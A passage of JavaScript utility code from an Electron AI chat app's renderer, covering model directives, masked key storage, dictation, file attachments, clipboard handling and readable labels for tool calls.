    if (dir) d.push(dir);
  }
  if (opts.webSearch) d.push('Use the WebSearch tool to find current, accurate, up-to-date information whenever the question benefits from it.');
  if (opts.project && opts.project.instructions) d.push('[Project: ' + opts.project.name + ']\nProject instructions (follow these):\n' + opts.project.instructions);
  // Item 66: a teammate's chat carries its instructions and memory (built in main: teammates.directiveFor).
  if (opts.teammate && typeof opts.teammate.directive === 'string' && opts.teammate.directive) d.push(opts.teammate.directive); // Pause stops check-ins only
  return d;
};
// Never ship a credential in the renderer bundle. The default is the keyless
// local FreeLLMAPI router; a real key is only ever typed by the user (and then
// persisted per endpoint in main's secret store; the window only sees it masked).
export const DEFAULT_PROVIDER = { baseURL: 'http://localhost:3001/v1', apiKey: '', model: 'auto', routingMode: 'direct', temperature: 0.7, maxTokens: 8192, reasoningLevel: 'auto', supportsTools: true };

// ---------- persistence helpers ----------
// Entries that may carry a provider key are read and written masked (providerKeyMask.js): the
// window never keeps a full key in localStorage.
export function loadJSON(key, fallback) {
  try { const v = localStorage.getItem(key); if (!v) return fallback; const parsed = JSON.parse(v); return SECRET_STORAGE_KEYS.has(key) ? maskSecrets(parsed) : parsed; } catch { return fallback; }
}
export function saveJSON(key, val) {
  if (key === LEGACY_KEYS_STORAGE) return; // provider keys live in main's secret store only
  try { localStorage.setItem(key, JSON.stringify(SECRET_STORAGE_KEYS.has(key) ? maskSecrets(val) : val)); } catch (_) {}
}

// Dismiss a popover on outside mousedown, Escape, or when focus moves into a
// guest <webview>/<iframe> (clicks inside a guest never reach this document, but
// the host window blurs). A plain app switch does NOT dismiss: a sign-in that
// opened the system browser, or a native file dialog, must not lose the menu.
export function useDismiss(open, refs, close) {
  const closeRef = useRef(close);
  closeRef.current = close;
  useEffect(() => {
    if (!open) return undefined;
    const inside = (t) => refs.some((r) => r && r.current && t && r.current.contains(t));
    const onDown = (e) => { if (!inside(e.target)) closeRef.current(); };
    // preventDefault marks the key as used, so Settings (which also closes on Escape) stays open.
    const onKey = (e) => { if (e.key === 'Escape') { e.preventDefault(); closeRef.current(); } };
    const onBlur = () => {
      setTimeout(() => {
        const ae = document.activeElement;
        const tag = ae && ae.tagName ? ae.tagName.toUpperCase() : '';
        if (tag === 'WEBVIEW' || tag === 'IFRAME') closeRef.current();
      }, 0);
    };
    document.addEventListener('mousedown', onDown, true);
    document.addEventListener('keydown', onKey);
    window.addEventListener('blur', onBlur);
    return () => {
      document.removeEventListener('mousedown', onDown, true);
      document.removeEventListener('keydown', onKey);
      window.removeEventListener('blur', onBlur);
    };
  }, [open]); // eslint-disable-line react-hooks/exhaustive-deps
}

// ---------- voice dictation (Web Speech API; matches Claude Desktop dictate) ----------
let _rec = null;
export function toggleDictation(inputRef, setDictating) {
  const SR = (window.SpeechRecognition || window.webkitSpeechRecognition);
  if (!SR) { if (window.autobot?.speak) window.autobot.speak(tf('Speech recognition is not available in this environment.')); return; }
  if (_rec) {
    // already listening → stop
    try { _rec.stop(); } catch {}
    setDictating(false);
    _rec = null;
    return;
  }
  const rec = new SR();
  rec.lang = speechLangFor(appLocale()); // dictate in the UI's language, not always English
  rec.interimResults = false;
  rec.continuous = false;
  rec.onresult = (e) => {
    const transcript = Array.from(e.results).map((r) => r[0].transcript).join(' ');
    if (inputRef.current) {
      const el = inputRef.current;
      const v = el.value;
      el.value = v ? v + ' ' + transcript : transcript;
      el.dispatchEvent(new Event('input', { bubbles: true }));
    }
  };
  // Only the live session may reset state: a stopped session's late onend must not clobber a newer one.
  rec.onend = () => { if (_rec !== rec) return; setDictating(false); _rec = null; };
  rec.onerror = () => { if (_rec !== rec) return; setDictating(false); _rec = null; };
  _rec = rec;
  setDictating(true);
  try { rec.start(); } catch { if (_rec === rec) { setDictating(false); _rec = null; } }
}

// Client-side File/Blob → attachment (used by drag-drop + paste). Images become
// base64 data-URLs for vision; text files are inlined up to a cap.
export const TEXT_EXT = /\.(txt|md|markdown|json|js|mjs|cjs|ts|tsx|jsx|py|rb|go|rs|java|c|cpp|h|hpp|cs|php|html|css|scss|less|xml|yaml|yml|toml|ini|sh|bash|zsh|fish|sql|log|csv|tsv|vue|svelte|graphql|gql|prisma|env|conf|gitignore|dockerfile)$/i;
export const IMAGE_EXT = /\.(png|jpe?g|gif|webp|bmp|avif|ico|tiff?)$/i;
export const EXTRACT_DOC_EXT = /\.(pdf|docx|xlsx|xls|xlsm|ods|pptx|zip|tar\.gz|tgz|epub|odt|rtf|csv|tsv)$/i;
export function readBlobAsDataUrl(blob) { return new Promise((res) => { const fr = new FileReader(); fr.onload = () => res(fr.result); fr.onerror = () => res(null); fr.readAsDataURL(blob); }); }
// The real disk path of a dropped File. Electron 32+ dropped File.path; the preload's webUtils bridge gives it.
export function pathOfFile(f) {
  try {
    if (typeof window !== 'undefined' && window.autobot && typeof window.autobot.getPathForFile === 'function') {
      const p = window.autobot.getPathForFile(f);
      if (p) return p;
    }
  } catch (_) {}
  return (f && f.path) || '';
}
// `opts.dirNames`: names of dropped folders (a folder is not a readable file): skipped with a notice.
export async function filesToAttachments(files, opts = {}) {
  const out = [];
  const dirNames = opts && opts.dirNames instanceof Set ? opts.dirNames : null;
  const skippedDirs = [];
  for (const f of Array.from(files || [])) {
    if (dirNames && dirNames.has(f.name)) { skippedDirs.push(f.name); continue; }
    const fpath = pathOfFile(f);
    const att = { name: f.name, path: fpath, size: f.size, isText: false, isImage: false, content: null, dataUrl: null };
    if (IMAGE_EXT.test(f.name)) {
      att.isImage = true;
      const r = await imageToDataUrl(f); // downscaled, EXIF/GPS stripped
      if (r.dataUrl) att.dataUrl = r.dataUrl; else att.error = r.error;
    } else if (EXTRACT_DOC_EXT.test(f.name) && f.size <= 25 * 1024 * 1024 && typeof window !== 'undefined' && window.autobot && typeof window.autobot.extractAttachment === 'function') {
      try {
        const ab = typeof f.arrayBuffer === 'function' ? await f.arrayBuffer() : null;
        const extRes = await window.autobot.extractAttachment({
          name: f.name,
          path: fpath,
          buffer: ab ? new Uint8Array(ab) : null,
        });
        if (extRes && extRes.content) {
          att.content = extRes.content;
          att.isText = true;
          att.extractedFormat = extRes.format || '';
        }
      } catch (_) {}
      if (!att.content && TEXT_EXT.test(f.name) && f.size <= 200 * 1024) {
        try { const txt = await f.text(); if (!txt.includes('\u0000')) { att.content = txt; att.isText = true; } } catch (_) {}
      }
    } else if (TEXT_EXT.test(f.name) && f.size <= 200 * 1024) {
      try { const txt = await f.text(); if (!txt.includes('\u0000')) { att.content = txt; att.isText = true; } } catch (_) {}
    }
    out.push(att);
  }
  if (skippedDirs.length && typeof window !== 'undefined') {
    try { window.dispatchEvent(new CustomEvent('akron:notice', { detail: { text: `A folder cannot be attached by dropping (${skippedDirs.slice(0, 3).join(', ')}). Drop the files inside it, or open it as the workspace.` } })); } catch (_) {}
  }
  return out;
}


export function uid() { return 'x' + Math.random().toString(36).slice(2) + Date.now().toString(36); }

// Re-render on a timer while a run is active so elapsed time / spinners stay live.
export function useTicker(active, ms = 500) {
  const [now, setNow] = useState(() => Date.now());
  useEffect(() => {
    if (!active) return undefined;
    setNow(Date.now());
    const t = setVisibleInterval(() => setNow(Date.now()), ms); // item 46r: a hidden window's clock waits
    return () => clearVisibleInterval(t);
  }, [active, ms]);
  return now;
}

export function fmtElapsed(ms) {
  return fmtElapsedFor(ms, appLocale());
}

let __lastCopiedText = '';
let __lastCopiedAt = 0;

function emitCopiedOnce(text, kind) {
  const now = Date.now();
  if (text === __lastCopiedText && (now - __lastCopiedAt) < 350) return;
  __lastCopiedText = text;
  __lastCopiedAt = now;
  try {
    window.dispatchEvent(new CustomEvent('akron:copied', { detail: { text, kind } }));
  } catch (_) {}
}

/**
 * Copy text to the system clipboard using Electron's native OS clipboard IPC first,
 * verifying read-back, then falling back to navigator.clipboard and hidden textarea copy.
 */
export async function copyTextToClipboard(text) {
  const str = String(text == null ? '' : text);
  if (!str) return false;
  let copied = false;
  try {
    if (typeof window !== 'undefined' && window.autobot && typeof window.autobot.clipboardWrite === 'function') {
      const r = await window.autobot.clipboardWrite(str);
      if (r && r.ok !== false) {
        if (r.verified === true || typeof window.autobot.clipboardRead !== 'function') {
          copied = true;
        } else {
          const check = await window.autobot.clipboardRead().catch(() => '');
          if (check === str) copied = true;
        }
      }
    }
  } catch (_) {}
  if (!copied) {
    try {
      if (typeof navigator !== 'undefined' && navigator.clipboard && typeof navigator.clipboard.writeText === 'function') {
        await navigator.clipboard.writeText(str);
        copied = true;
      }
    } catch (_) {}
  }
  if (!copied && typeof document !== 'undefined') {
    let ta = null;
    const sel = typeof window !== 'undefined' && window.getSelection ? window.getSelection() : null;
    const savedRanges = [];
    if (sel) {
      for (let i = 0; i < sel.rangeCount; i++) savedRanges.push(sel.getRangeAt(i));
    }
    try {
      ta = document.createElement('textarea');
      ta.value = str;
      ta.setAttribute('readonly', '');
      ta.style.cssText = 'position:fixed;left:-9999px;top:-9999px;opacity:0;';
      document.body.appendChild(ta);
      ta.focus();
      ta.select();
      copied = document.execCommand('copy');
    } catch (_) {
    } finally {
      if (ta && ta.parentNode) ta.parentNode.removeChild(ta);
      if (sel) {
        try {
          sel.removeAllRanges();
          for (const r of savedRanges) sel.addRange(r);
        } catch (_) {}
      }
    }
  }
  return copied;
}

export async function readTextFromClipboard() {
  try {
    if (typeof window !== 'undefined' && window.autobot && typeof window.autobot.clipboardRead === 'function') {
      const t = await window.autobot.clipboardRead();
      if (typeof t === 'string' && t.length > 0) return t;
    }
  } catch (_) {}
  try {
    if (typeof navigator !== 'undefined' && navigator.clipboard && typeof navigator.clipboard.readText === 'function') {
      const t = await navigator.clipboard.readText();
      if (typeof t === 'string' && t.length > 0) return t;
    }
  } catch (_) {}
  return '';
}

function setNativeInputValue(el, nextValue) {
  if (!el) return;
  try {
    const proto = el.tagName === 'TEXTAREA'
      ? (typeof window !== 'undefined' && window.HTMLTextAreaElement && window.HTMLTextAreaElement.prototype)
      : (typeof window !== 'undefined' && window.HTMLInputElement && window.HTMLInputElement.prototype);
    const setter = proto ? Object.getOwnPropertyDescriptor(proto, 'value')?.set : null;
    if (typeof setter === 'function') setter.call(el, nextValue);
    else el.value = nextValue;
  } catch (_) {
    el.value = nextValue;
  }
}

function insertTextIntoEditable(el, text) {
  if (!el || text == null) return false;
  const str = String(text);
  try {
    if (el.tagName === 'TEXTAREA' || el.tagName === 'INPUT') {
      const start = typeof el.selectionStart === 'number' ? el.selectionStart : el.value.length;
      const end = typeof el.selectionEnd === 'number' ? el.selectionEnd : el.value.length;
      const next = el.value.slice(0, start) + str + el.value.slice(end);
      setNativeInputValue(el, next);
      const caret = start + str.length;
      try { el.setSelectionRange(caret, caret); } catch (_) {}
      el.dispatchEvent(new Event('input', { bubbles: true }));
      return true;
    }
    if (el.isContentEditable) {
      document.execCommand('insertText', false, str);
      return true;
    }
  } catch (_) {}
  return false;
}

export function getActiveSelectedText() {
  if (typeof window === 'undefined' || typeof document === 'undefined') return '';
  try {
    const sel = window.getSelection ? window.getSelection() : null;
    const domStr = sel ? String(sel.toString() || '') : '';
    if (domStr && domStr.trim().length > 0) return domStr;
  } catch (_) {}
  try {
    const ae = document.activeElement;
    if (ae && (ae.tagName === 'TEXTAREA' || ae.tagName === 'INPUT') && typeof ae.selectionStart === 'number' && typeof ae.selectionEnd === 'number' && ae.selectionEnd > ae.selectionStart) {
      const sub = String(ae.value || '').slice(ae.selectionStart, ae.selectionEnd);
      if (sub && sub.trim().length > 0) return sub;
    }
  } catch (_) {}
  try {
    // The cache only stands in for a selection that was lost to a click on a button; in an editable
    // field (composer, input) nothing selected there means nothing to copy.
    const ae = document.activeElement;
    if (ae && (ae.tagName === 'TEXTAREA' || ae.tagName === 'INPUT' || ae.isContentEditable)) return '';
    const cached = window.__akronLastSelection;
    if (cached && cached.text && (Date.now() - (cached.at || 0) < 15000)) {
      return cached.text;
    }
  } catch (_) {}
  return '';
}

if (typeof window !== 'undefined' && typeof document !== 'undefined' && !window.__akronClipboardTrackerInstalled) {
  window.__akronClipboardTrackerInstalled = true;
  window.__akronLastSelection = { text: '', msgId: '', at: 0 };
  window.__akronGetSelectedText = getActiveSelectedText;

  const isMac = /mac/i.test(String((navigator && (navigator.platform || navigator.userAgent)) || ''));

  const updateCachedSelection = () => {
    try {
      const sel = window.getSelection ? window.getSelection() : null;
      const s = sel ? String(sel.toString() || '') : '';
      if (s && s.trim().length > 0) {
        let msgId = '';
        const node = sel.anchorNode || sel.focusNode;
        const el = node && (node.nodeType === 1 ? node : node.parentElement);
        const msgEl = el && el.closest ? el.closest('.msg[data-msg-id]') : null;
        if (msgEl) msgId = msgEl.getAttribute('data-msg-id') || '';
        window.__akronLastSelection = { text: s, msgId, at: Date.now() };
      }
    } catch (_) {}
  };
  // A selection that was cleared (Esc, Tab, a click elsewhere) is gone: Cmd/Ctrl+C must not copy the old text.
  const clearCachedSelectionIfEmpty = () => {
    try {
      const sel = window.getSelection ? window.getSelection() : null;
      const s = sel ? String(sel.toString() || '') : '';
      if (!s || !s.trim()) window.__akronLastSelection = { text: '', msgId: '', at: 0 };
    } catch (_) {}
  };

  document.addEventListener('selectionchange', () => { updateCachedSelection(); clearCachedSelectionIfEmpty(); }, true);
  document.addEventListener('mouseup', updateCachedSelection, true);
  document.addEventListener('keyup', updateCachedSelection, true);

  document.addEventListener('mousedown', (e) => {
    if (e.button !== 0) return;
    const t = e.target && (e.target.nodeType === 1 ? e.target : e.target.parentElement);
    if (t && t.closest && t.closest('.copy-btn, .response-action-btn, .msg-user-mini-btn, .msg-toolbar, .conv-pop-item, .response-share-menu')) {
      return;
    }
    setTimeout(() => {
      try {
        const sel = window.getSelection ? window.getSelection() : null;
        const s = sel ? String(sel.toString() || '') : '';
        if (!s || !s.trim()) {
          window.__akronLastSelection = { text: '', msgId: '', at: 0 };
        }
      } catch (_) {}
    }, 120);
  }, true);

  window.addEventListener('keydown', (e) => {
    if (e.repeat) return;
    const k = String(e.key || '').toLowerCase();
    const code = e.code;
    const modOnly = (e.metaKey || e.ctrlKey) && !e.shiftKey && !e.altKey;
    const ae = document.activeElement;
    const inEditable = !!(ae && (ae.tagName === 'TEXTAREA' || ae.tagName === 'INPUT' || ae.isContentEditable));
    const inMonaco = !!(ae && ae.closest && ae.closest('.monaco-editor'));
    const inTerminal = !!(ae && ae.closest && ae.closest('.xterm'));

    // Ctrl+C / Cmd+C anywhere with active/cached selection (except inside Monaco or xterm)
    if (modOnly && (k === 'c' || code === 'KeyC') && !inMonaco && !inTerminal) {
      const txt = getActiveSelectedText();
      if (!txt) return;
      e.preventDefault();
      e.stopPropagation();
      copyTextToClipboard(txt).then((ok) => {
        if (ok) emitCopiedOnce(txt, 'selection');
      });
      return;
    }

    // On macOS, Cocoa binds Ctrl+V to pageDown, Ctrl+A to lineStart, etc. Make Ctrl+V/Ctrl+X/Ctrl+A work cleanly everywhere!
    if (isMac && e.ctrlKey && !e.metaKey && !e.shiftKey && !e.altKey && !inMonaco && !inTerminal) {
      if (k === 'v' || code === 'KeyV') {
        e.preventDefault();
        e.stopPropagation();
        const target = inEditable ? ae : visibleMatch('.composer textarea');
        readTextFromClipboard().then((txt) => {
          if (txt && target) {
            if (!inEditable) { try { target.focus(); } catch (_) {} }
            insertTextIntoEditable(target, txt);
            return;
          }
          if (!txt && typeof window !== 'undefined' && window.autobot && typeof window.autobot.clipboardReadImage === 'function') {
            window.autobot.clipboardReadImage().then((imgRes) => {
              if (imgRes && imgRes.ok && imgRes.hasImage && imgRes.dataUrl) {
                window.dispatchEvent(new CustomEvent('akron:clipboard-image', { detail: imgRes }));
              }
            }).catch(() => {});
          }
        });
        return;
      }
      if (inEditable && (k === 'x' || code === 'KeyX') && (ae.tagName === 'TEXTAREA' || ae.tagName === 'INPUT')) {
        const s = ae.selectionStart;
        const en = ae.selectionEnd;
        if (typeof s === 'number' && typeof en === 'number' && en > s) {
          e.preventDefault();
          e.stopPropagation();
          const cutText = ae.value.slice(s, en);
          setNativeInputValue(ae, ae.value.slice(0, s) + ae.value.slice(en));
          try { ae.setSelectionRange(s, s); } catch (_) {}
          ae.dispatchEvent(new Event('input', { bubbles: true }));
          copyTextToClipboard(cutText);
        }
        return;
      }
      if (inEditable && (k === 'a' || code === 'KeyA') && (ae.tagName === 'TEXTAREA' || ae.tagName === 'INPUT')) {
        e.preventDefault();
        e.stopPropagation();
        try { ae.select(); } catch (_) {}
        return;
      }
    }
  }, true);

  window.addEventListener('copy', (e) => {
    const ae = document.activeElement;
    if (ae && ae.closest && (ae.closest('.monaco-editor') || ae.closest('.xterm'))) return;
    const txt = getActiveSelectedText();
    if (!txt) return;
    try {
      if (e.clipboardData) {
        e.clipboardData.setData('text/plain', txt);
        e.preventDefault();
      }
    } catch (_) {}
    copyTextToClipboard(txt).then((ok) => {
      if (ok) emitCopiedOnce(txt, 'selection');
    });
  }, true);

  document.addEventListener('click', (e) => {
    const t = e.target && (e.target.nodeType === 1 ? e.target : e.target.parentElement);
    const btn = t && t.closest ? t.closest('.copy-btn') : null;
    if (!btn) return;
    let code = '';
    try {
      code = btn.dataset && btn.dataset.code ? decodeURIComponent(btn.dataset.code) : '';
    } catch (_) {
      code = (btn.dataset && btn.dataset.code) || '';
    }
    if (!code) {
      const cb = btn.closest('.codeblock, .artifact-body');
      const codeEl = cb ? cb.querySelector('pre code, pre') : null;
      if (codeEl) code = codeEl.textContent || '';
    }
    if (!code) return;
    e.stopPropagation();
    copyTextToClipboard(code).then((ok) => {
      if (!ok) return;
      btn.textContent = tf('Copied!');
      setTimeout(() => { btn.textContent = tf('Copy'); }, 1200);
      emitCopiedOnce(code, 'code');
    });
  }, true);
}

/**
 * Extract plain markdown/text content from a message, reconstructing from segments
 * when m.content is empty or partial.
 */
export function extractMessageText(m) {
  if (!m) return '';
  if (m.content != null && String(m.content).length > 0) return String(m.content);
  if (Array.isArray(m.segments) && m.segments.length > 0) {
    return m.segments
      .filter((s) => s && s.type !== 'thinking' && s.text)
      .map((s) => s.text)
      .join('\n\n');
  }
  return '';
}

// Labels this session made, split as they were built: a translated label ("Heute · 09:38") is never
// parsed back by English words. Older or foreign labels fall back to the English parse below.
const TS_PARTS = new Map();
function rememberTimestamp(parts) {
  const label = joinTimestampParts(parts);
  if (TS_PARTS.size >= 500) TS_PARTS.clear();
  TS_PARTS.set(label, { day: parts.day, time: parts.time, near: !!parts.near });
  return label;
}

/**
 * Item 88 (owner, 4 Dec 11:38): an answer's footer stays on one line, so a narrow chat drops the
 * "Today · " (or "5m ago · ") part of its time first. "Today · 09:38" → { day: 'Today', time:
 * '09:38', near: true }; an older date is kept (near: false), since the time alone would mislead.
 */
export function splitMessageTimestamp(label) {
  const s = String(label || '');
  const known = TS_PARTS.get(s);
  if (known) return { ...known };
  const cut = s.lastIndexOf(' · ');
  if (cut <= 0) return { day: '', time: s, near: false };
  const day = s.slice(0, cut);
  return { day, time: s.slice(cut + 3), near: /^(Today|just now|\d+[mh] ago)$/.test(day) };
}

export function fmtMessageFullTimestamp(ts) {
  const num = Number(ts);
  if (!Number.isFinite(num) || num <= 0) return '';
  try {
    return fmtDateTime(num) || new Date(num).toLocaleString();
  } catch {
    return '';
  }
}

/** The message footer's time in the UI's language ("Today · 09:38", "Heute · 09:38", "5 Dez. · 09:38"). */
export function fmtMessageTimestamp(ts, format = 'date-time') {
  const parts = messageTimestampParts(ts, format, appLocale());
  return parts ? rememberTimestamp(parts) : '';
}

export function shortPath(p) {
  p = String(p || '').replace(/\\/g, '/');
  const parts = p.split('/').filter(Boolean);
  return parts.length > 2 ? '…/' + parts.slice(-2).join('/') : p;
}

// Turn a raw tool call into the human line Example shows ("Writing index.html").
// A finished tool row reads in the past tense: "Ran npm test", not "Running"
// (a failed command kept saying "Running" next to its warning icon).
const PAST_VERBS = {
  Running: 'Ran', Writing: 'Wrote', Editing: 'Edited', Reading: 'Read', 'Finding files': 'Found files',
  Searching: 'Searched', Browsing: 'Browsed', 'Updating plan': 'Updated plan', Creating: 'Created',
  Delegating: 'Delegated', 'Orchestrating swarm': 'Ran a team', 'Generating image': 'Generated image',
  'Editing image': 'Edited image', 'Generating video': 'Generated video', 'Editing video': 'Edited video',
  'Reading document': 'Read document', 'Creating document': 'Created document', 'Reverse engineering': 'Reverse engineered',
  Asking: 'Asked', 'Reporting back': 'Reported back', 'Loading skill': 'Loaded skill', 'Loading tools': 'Loaded tools', Using: 'Used',
};
// The other tools in words, while it runs and when it is done: the chat showed their inner names ("verify_ui", "browser_click"; owner,
// 25 Dec 2026: every step in natural words). A tool that is not in the list reads "Used github · create issue".
const TOOL_WORDS = {
  verify_ui: ['Checking the page', 'Checked the page'], preview_deploy: ['Putting a preview online', 'Put a preview online'], codebasesearch: ['Searching the project', 'Searched the project'], codebase_search: ['Searching the project', 'Searched the project'],
  applypatch: ['Editing files', 'Edited files'], apply_patch: ['Editing files', 'Edited files'], ls: ['Looking into a folder', 'Looked into a folder'], list_dir: ['Looking into a folder', 'Looked into a folder'],
  notebookread: ['Reading a notebook', 'Read a notebook'], notebookedit: ['Editing a notebook', 'Edited a notebook'], killshell: ['Stopping a command', 'Stopped a command'], taskstop: ['Stopping a task', 'Stopped a task'], taskoutput: ['Reading what a task wrote', 'Read what a task wrote'], bashoutput: ['Reading what a command wrote', 'Read what a command wrote'],
  memory_add: ['Remembering something', 'Remembered something'], memory_list: ['Looking into its memory', 'Looked into its memory'], memory_delete: ['Forgetting something', 'Forgot something'],
  run_in_terminal: ['Running in the terminal', 'Ran in the terminal'], read_terminal: ['Reading the terminal', 'Read the terminal'], open_terminal_tab: ['Opening a terminal', 'Opened a terminal'],
  browser_read: ['Reading the page', 'Read the page'], browser_snapshot: ['Looking at the page', 'Looked at the page'], browser_screenshot: ['Looking at the page', 'Looked at the page'], browser_click: ['Clicking in the page', 'Clicked in the page'], browser_type: ['Typing into the page', 'Typed into the page'],
  browser_press: ['Pressing a key', 'Pressed a key'], browser_scroll: ['Scrolling the page', 'Scrolled the page'], browser_hover: ['Pointing at something', 'Pointed at something'], browser_select: ['Choosing in the page', 'Chose in the page'], browser_wait_for: ['Waiting for the page', 'Waited for the page'],
  browser_js: ['Running a script in the page', 'Ran a script in the page'], browser_back: ['Going back a page', 'Went back a page'], browser_forward: ['Going forward a page', 'Went forward a page'], browser_reload: ['Loading the page again', 'Loaded the page again'], browser_tabs: ['Looking at the tabs', 'Looked at the tabs'],
};
const DONE_WORDS = Object.fromEntries(Object.values(TOOL_WORDS));
export function pastVerb(verb) {
  const v = String(verb || '');
  return PAST_VERBS[v] || DONE_WORDS[v] || v;
}
// A file change that failed or was declined did not happen: "Wrote" beside the warning said it
// did (item 82 F39: a write declined from the phone read "Wrote …/vex/deny-test2.txt").
const FAILED_VERBS = { Writing: 'Not written', Editing: 'Not edited', Creating: 'Not created' };
// A declined call never ran (item 82 F42: a command declined on the phone read "Ran date > …");
// a command that ran and failed keeps "Ran" beside its warning.
// A skipped question (item 95, hand test 4 Dec 20:16): "Skipped Which mould release do you use?".
const DECLINED_VERBS = { Running: 'Not run', Reading: 'Not read', 'Finding files': 'Not searched', Searching: 'Not searched', Browsing: 'Not opened', Asking: 'Skipped' };
export function failedVerb(verb, declined = false) {
  const v = String(verb || '');
  if (v === 'Asking') return declined ? 'Skipped' : 'Not answered'; // item 95 F4: a question the turn's stop closed
  return FAILED_VERBS[v] || (declined && DECLINED_VERBS[v]) || pastVerb(v);
}

// A finished step in a few words, for the one line over several steps ("Ran 2 commands, clicked in the page, used SwoopDive").
const DONE_SHORT = {
  'Browser Bot': 'used the Browser Bot', SwoopDive: 'used SwoopDive', Computer: 'used the computer', 'Waiting on you': 'waited for you', Working: '',
  'Loading skill': 'loaded a skill', 'Loading tools': 'loaded its tools', 'Generating image': 'made a picture', 'Editing image': 'edited a picture',
  'Generating video': 'made a video', 'Editing video': 'edited a video', 'Reading document': 'read a document', 'Creating document': 'made a document',
  Creating: 'made an artifact', 'Orchestrating swarm': 'ran a team', 'Reporting back': 'reported back',
};
export function doneInWords(name) {
  const { verb, target } = describeTool(name, {});
  if (verb === 'Using') return `used ${target}`;
  if (verb.startsWith('REA · ') || verb === 'Reverse engineering') return 'used REA';
  if (verb in DONE_SHORT) return DONE_SHORT[verb];
  const done = pastVerb(verb);
  return done.charAt(0).toLowerCase() + done.slice(1);
}

// The questions an AskUserQuestion call asks, joined (its list may come as JSON text).
function askedQuestions(a) {
  let list = a.questions;
  if (typeof list === 'string') { try { list = JSON.parse(list); } catch (_) { list = null; } }
  const qs = Array.isArray(list) && list.length ? list : [a]; // item 95 F5: every question the call asks, not only the first
  return qs.map((q) => String((q && (q.question || q.header)) || '').replace(/\s+/g, ' ').trim()).filter(Boolean).join(' · ');
}

// What a SwoopDive call does on the screen, in a few words: the job, or its steps ("click View menu · type 63*27").
function swoopdiveStep(a) {
  if (a.task) return String(a.task).slice(0, 90);
  if (a.did) return String(a.did).slice(0, 160); // the quick way (electron/swoopdive-drive.js): what the hands did, as they did it
  if (a.result) return String(a.result).slice(0, 90);
  const list = Array.isArray(a.steps) ? a.steps : [a];
  return list.map((s) => (s && s.action ? [s.action, s.given === true || s.password ? 'the password' : String(s.name || s.target || s.text || s.combo || s.app || '').replace(/\s+/g, ' ').trim()].filter(Boolean).join(' ') : '')).filter(Boolean).join(' · ').slice(0, 90);
}

export function describeTool(name, args) {
  const a = args || {};
  const base = (p) => String(p || '').replace(/\\/g, '/').split('/').filter(Boolean).pop() || '';
  const pick = a.command || a.cmd || a.script || a.CommandLine || a.commandLine || ''; // Antigravity: CommandLine
  const firstLine = String(pick).split('\n')[0].trim();
  // Akron's own tools reach a CLI as mcp__akron__<name>; the row names the tool, not the plumbing (item 92 F10).
  switch (String(name || '').replace(/^mcp__akron__/, '')) {
    case 'ext_browser': { // the Akron Browser Bot in the user's own browser
      const act = String(a.action || a.tool || '').replace(/^sidepanel_/, 'side panel ').replace(/_/g, ' ').trim();
      const where = String(a.url || (a.args && a.args.url) || a.prompt || a.text || a.selector || '').replace(/^https?:\/\//, '').slice(0, 60);
      return { verb: 'Browser Bot', target: [act, where].filter(Boolean).join(' · '), icon: 'Globe' };
    }
    case 'Bash': case 'run_command': case 'run_terminal_cmd': case 'exec_command': case 'shell': return { verb: 'Running', target: firstLine.slice(0, 90), icon: 'Play' };
    case 'Write': return { verb: 'Writing', target: shortPath(a.path || a.file_path || a.filename), icon: 'File' };
    case 'Edit': case 'MultiEdit': case 'StrReplace': return { verb: 'Editing', target: shortPath(a.path || a.file_path || a.filename), icon: 'Settings' };
    case 'Read': case 'ReadFile': return { verb: 'Reading', target: shortPath(a.path || a.file_path), icon: 'Eye' };
    case 'Glob': return { verb: 'Finding files', target: String(a.pattern || a.glob || '').slice(0, 60), icon: 'Search' };
    case 'Grep': case 'Search': return { verb: 'Searching', target: String(a.pattern || a.query || '').slice(0, 60), icon: 'Search' };
    case 'WebFetch': case 'WebSearch': case 'browser_open': case 'browser_navigate': return { verb: 'Browsing', target: String(a.url || a.query || '').slice(0, 70), icon: 'Globe' };
    case 'TodoWrite': {
      const now = (Array.isArray(a.todos) ? a.todos : []).find((t) => t && t.status === 'in_progress'); // a model may send the list as text
      return { verb: 'Updating plan', target: now ? String(now.content || now.activeForm || '').slice(0, 70) : '', icon: 'Check' };
    }
    case 'Artifact': return { verb: 'Creating', target: a.name || a.language || 'artifact', icon: 'Sparkles' };
    case 'Task': case 'Agent': return { verb: 'Delegating', target: String(a.description || a.prompt || '').slice(0, 60), icon: 'Sparkles' };
    case 'SubagentHandback': return { verb: 'Reporting back', target: '', icon: 'Sparkles' }; // item 93 F3: a helper's report
    case 'Swarm': return { verb: 'Orchestrating swarm', target: String(a.goal || a.objective || '').slice(0, 70), icon: 'AgentsSimple' };
    case 'GenerateImage': case 'create_image': return { verb: 'Generating image', target: String(a.prompt || a.output_path || '').slice(0, 60), icon: 'Palette' };
    case 'EditImage': case 'edit_image': return { verb: 'Editing image', target: shortPath(a.input_path || a.path), icon: 'Palette' };
    case 'GenerateVideo': case 'generate_video': return { verb: 'Generating video', target: String(a.prompt || a.output_path || '').slice(0, 60), icon: 'Play' };
    case 'EditVideo': case 'edit_video': return { verb: 'Editing video', target: shortPath(a.input_path || a.path), icon: 'Play' };
    case 'ReadDocument': return { verb: 'Reading document', target: shortPath(a.path || a.file_path), icon: 'File' };
    case 'GenerateDocument': return { verb: 'Creating document', target: String(a.format || a.output_path || '').slice(0, 50), icon: 'FileAdd' };
    case 'rea': return { verb: 'Reverse engineering', target: String(a.tool || a.query || a.action || '').slice(0, 70), icon: 'Orbit' };
    case 'AskUser': case 'exitPlanMode': return { verb: 'Waiting on you', target: '', icon: 'Clock' };
    case 'AskUserQuestion': return { verb: 'Asking', target: askedQuestions(a).slice(0, 90), icon: 'Clock' }; // item 95
    // Item 92 F11: the CLI's own loaders read as what they do, not as their internal names.
    case 'Skill': return { verb: 'Loading skill', target: String(a.skill || a.name || a.command || '').slice(0, 60), icon: 'Sparkles' };
    case 'ToolSearch': return { verb: 'Loading tools', target: String(a.query || '').replace(/^select:/, '').replace(/mcp__akron__/g, '').replace(/\bext_browser\b/g, 'Browser Bot').replace(/,/g, ', ').slice(0, 60), icon: 'Wrench' };
    default: {
      const nStr = String(name || '');
      const comp = /^(?:mcp__akron__)?mcp__computer__(.+)$/.exec(nStr);
      if (comp && /^(?:swoop|deep)dive/.test(comp[1])) return { verb: 'SwoopDive', target: swoopdiveStep(a), icon: 'SwoopDive' };
      if (comp) return { verb: 'Computer', target: comp[1].replace(/_/g, ' '), icon: 'Wrench' }; // chats from before 1.8.60
      if (nStr.startsWith('mcp__rea__')) {
